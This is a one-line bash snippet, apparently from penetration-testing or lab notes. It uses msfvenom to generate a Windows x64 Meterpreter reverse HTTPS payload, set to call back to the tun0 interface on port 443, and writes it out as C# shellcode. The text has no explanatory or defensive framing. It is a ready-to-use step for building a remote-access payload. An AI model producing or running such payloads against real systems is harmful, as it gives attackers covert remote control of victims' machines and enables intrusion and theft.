```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=tun0 LPORT=443 -f csharp > cs.payload
```